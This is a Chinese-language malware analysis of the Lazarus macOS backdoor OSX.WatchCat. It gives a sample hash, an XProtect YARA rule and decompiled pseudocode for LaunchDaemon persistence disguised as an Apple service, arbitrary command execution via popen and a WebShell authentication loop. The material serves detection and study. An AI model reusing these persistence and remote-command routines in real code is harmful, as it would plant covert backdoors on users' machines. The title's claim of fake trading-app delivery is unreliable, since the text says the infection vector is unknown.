# [APT] Lazarus组织OSX.WatchCat与OSX.Yort伪装加密货币看盘与交易应用诱导安装植入WebShell远控案

* **攻击类型**：APT 伪装应用投递与持久化远控后门（涉足 macOS 加密资产目标的同源木马化应用投递脉络，具备 LaunchDaemon 持久化、`popen` 命令执行与内置 `Auth_WebShell` 鉴权通信）
* **活跃时间与地区**：2020 年 7 月公开披露（XProtect 2127 规则更新与安全研究员 Scott Knight 于 2020 年 7 月 24 日披露） · 全球范围（归因朝鲜 Lazarus APT 组织；原文未披露具体受害人数量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`OSX.WatchCat`（XProtect 签名 `XProtect_MACOS_580a1bc`，描述 `MACOS.580a1bc`；VirusTotal 部分引擎标记为 `NukeSpeed`），技术能力与 Lazarus 早期后门 `OSX.Yort` 等同源并新增 WebShell 能力
  * **样本 SHA-256**：`3bb96bfaf492782b38985f4bd6b7e7f9dc22c1332b42bb74b16041298fd31f93`（Mach-O 文件，大小 `< 500KB`）
  * **持久化配置与伪装标识**：`/Library/LaunchDaemons/com.apple.watchcat.plist`（Label 为 `com.apple.watchcat`，仿冒 Apple 反向 DNS 命名）
  * **WebShell 硬编码校验串与相关常量**：`259D7B1TE1002A65`、`Mozilla/5.0 (Macintosh...`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：初始投递与同源社工背景（基于报告披露的传播研判）

* **行为序列与强迫交互**：
  1. **公开初始向量缺失与同类手法归因**：Objective-See 报告明确指出，`OSX.WatchCat` 当时公开披露的信息仅限于 Apple XProtect（v2127）检测规则与二进制样本，其确切初始感染向量尚属未知（"Infection Vector: Unknown"）。
  2. **Lazarus 既定 macOS 社工投递模式**：报告结合 Lazarus 组织长期针对 macOS 用户的同类操作指出，该组织惯常通过搭建虚假加密货币网站、发送邮件链接或伪装双因素认证/交易工具等木马化应用（如报告同篇剖析的 `OSX.AppleJeus` 脉络及 `MinaOTP` / `TinkaOTP.dmg` 案例），诱导目标用户下载并运行恶意程序包，因此研判 `OSX.WatchCat` 极可能采用相似的木马化应用形式分发。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（报告中明确标注 `OSX.WatchCat` 的感染向量暂缺，仅援引 Lazarus 组织过往伪装加密货币网站与木马化应用的社工模式）。

#### 阶段 2：用户放行运行与 LaunchDaemon 持久化安装

* **行为序列与强迫交互**：
  1. **读取/构造嵌入式守护进程配置**：恶意 Mach-O 二进制运行后，在 `_InsertToLaunchDaemons` 函数中动态格式化内嵌的 XML 属性列表模板，将自身二进制完整路径写入 `ProgramArguments`，并指定服务标签为 `com.apple.watchcat`（开启 `RunAtLoad` 为 `true`）。
  2. **写入系统级自启目录**：程序拼接路径 `/Library/LaunchDaemons/com.apple.watchcat.plist`，调用 `fopen(..., "wb")` 与 `fwrite` 写出配置文件，随后调用 `chmod(path, 444o)` 设置文件权限，确保系统重启后自动以守护进程身份运行。
  3. **立即拉起后台服务**：为避免等待重启，`SinLaunchCTL` 函数拼接命令行 `launchctl load /Library/LaunchDaemons/com.apple.watchcat.plist > /dev/null 2>&1 &` 并调用 `popen(..., "r")` 静默加载运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：系统指纹采集与 Auth_WebShell 鉴权回连

* **行为序列与强迫交互**：
  1. **宿主系统信息收集**：从 XProtect 规则特征可见，样本内置调用 `sw_vers -productName`、`sw_vers -productVersion`、`sw_vers -buildVersion` 获取 macOS 版本信息，并携带 `Mozilla/5.0 (Macintosh...` User-Agent 伪装浏览器通信。
  2. **WebShell 轮询与挑战应答校验**：主循环 `Start` 周期性调用 `Auth_WebShell` 函数，生成随机数 `_g_nBoardID`（范围计算后格式化为 4 位数字 `%04d`）与另一随机数 `var_A4`，连同硬编码的 16 字节特征值 `259D7B1TE1002A65` 通过 `SendRawData` 发送至远控端，随后通过 `RecvRawData` 读取 4 字节响应并与 `_g_nBoardID` 格式化字符串比对校验，完成 WebShell 通信鉴权。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：C2 指令解析与任意远程命令/文件控制

* **行为序列与强迫交互**：
  1. **远控心跳与任务分发**：`CmdProc` 函数通过 `SendMsgOnlyType`（底层使用 `libcurl` API）向远程 C2 服务器发送消息并解析服务端返回指令，能力脉络与 `OSX.Yort` 等早期 Lazarus macOS 后门一致。
  2. **远程 Shell 执行与文件/进程控制**：
     * 调用 `MsgCmd` 将远程下发参数拼接为 `"%s 2>&1"` 并经 `popen(buffer, "r")` 执行任意系统命令；
     * 支持文件下载、文件上传、进程终止（`MsgPK`）以及文件删除（`MsgSdel`）等完整远控操作。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **XProtect 2127 静态检测规则（`XProtect_MACOS_580a1bc`）**：
```yara
rule XProtect_MACOS_580a1bc
{
    meta:
      description = "MACOS.580a1bc"
    strings:
      $s1 = { 73 77 5F 76 65 72 73 20 2D 70 72 6F 64 75 63 74 4E 61 6D 65 } // sw_vers -productName
      $s2 = { 73 77 5F 76 65 72 73 20 2D 70 72 6F 64 75 63 74 56 65 72 73 69 6F 6E } // sw_vers -productVersion
      $s3 = { 73 77 5F 76 65 72 73 20 2D 62 75 69 6C 64 56 65 72 73 69 6F 6E } // sw_vers -buildVersion
      $s4 = { 4D 6F 7A 69 6C 6C 61 2F 35 2E 30 20 28 4D 61 63 69 6E 74 6F 73 ... } // Mozilla/5.0 (Macintosh...
      $s5 = { 63 6F 6D 2E 61 70 70 6C 65 2E 77 61 74 63 68 63 61 74 2E 70 6C 69 73 74 } // com.apple.watchcat.plist
    condition:
      Macho and filesize < 500KB and all of them
}
```
* **LaunchDaemon 持久化写入与立即加载（`_InsertToLaunchDaemons` & `SinLaunchCTL`）**：
```c
int _InsertToLaunchDaemons(int arg0, int arg1) {
   plist = malloc(strlen(arg0) + 0x400);
   sprintf_chk(plist, 0x0, 0xffffffffffffffff, "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n<dict>\n<key>Label</key>\n<string>com.apple.watchcat</string>\n<key>ProgramArguments</key>\n<arr...", arg0, arg1);

   sprintf_chk(path, 0x0, 0x104, "/Library/LaunchDaemons/%s", "com.apple.watchcat.plist");
   file = fopen(path, "wb");
   if (file != 0x0) {
     fwrite(plist, strlen(plist), 0x1, rbx);
     fclose(file);
     chmod(path, 444o);
   }
   ...
}

int SinLaunchCTL() {
   sprintf_chk(path, 0x0, 0x104, "/Library/LaunchDaemons/%s", "com.apple.watchcat.plist");
   sprintf_chk(command, 0x0, 0x200, "launchctl load %s > /dev/null 2>&1 &", path);
   rax = popen(command, "r");
   ...
}
```
* **任意命令执行与 WebShell 鉴权循环（`MsgCmd` & `Auth_WebShell`）**：
```c
int MsgCmd(int arg0) {
   buffer = malloc(SAR(0x1000000000 + (strlen(arg0) << 0x20), 0x20));
   __sprintf_chk(buffer, 0x0, 0xffffffffffffffff, "%s 2>&1", arg0);
   popen(buffer, "r");
}

int Auth_WebShell() {
   ...
   rax = rand();
   _g_nBoardID = rax + -((0xffffffffe90452d5 * rax >> 0x2d) * 0x2328) + 0x3e8;
   *(&var_60 + 0x8) = '56A2001E';
   var_60 = 'T1B7D952'; // 拼接为 259D7B1TE1002A65

   var_A4 = rand();
   rax = SendRawData(_g_HttpSetting, ..., &var_60, &var_A4, 0x4);
   if (rax != 0x0) {
           rbx = 0x0;
           rax = RecvRawData(&var_80, 0x4);
           if (rax != 0x0) {
                   __sprintf_chk(&var_A0, 0x0, 0x20, "%04d", *(int32_t *)_g_nBoardID);
                   rax = strcmp(&var_A0, &var_80);
                   rbx = rax == 0x0 ? 0x1 : 0x0;
           }
   }
   ...
   return rax;
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2020: Lazarus OSX.WatchCat and OSX.Yort Backdoor Analysis](https://objective-see.org/downloads/MacMalware_2020.pdf)
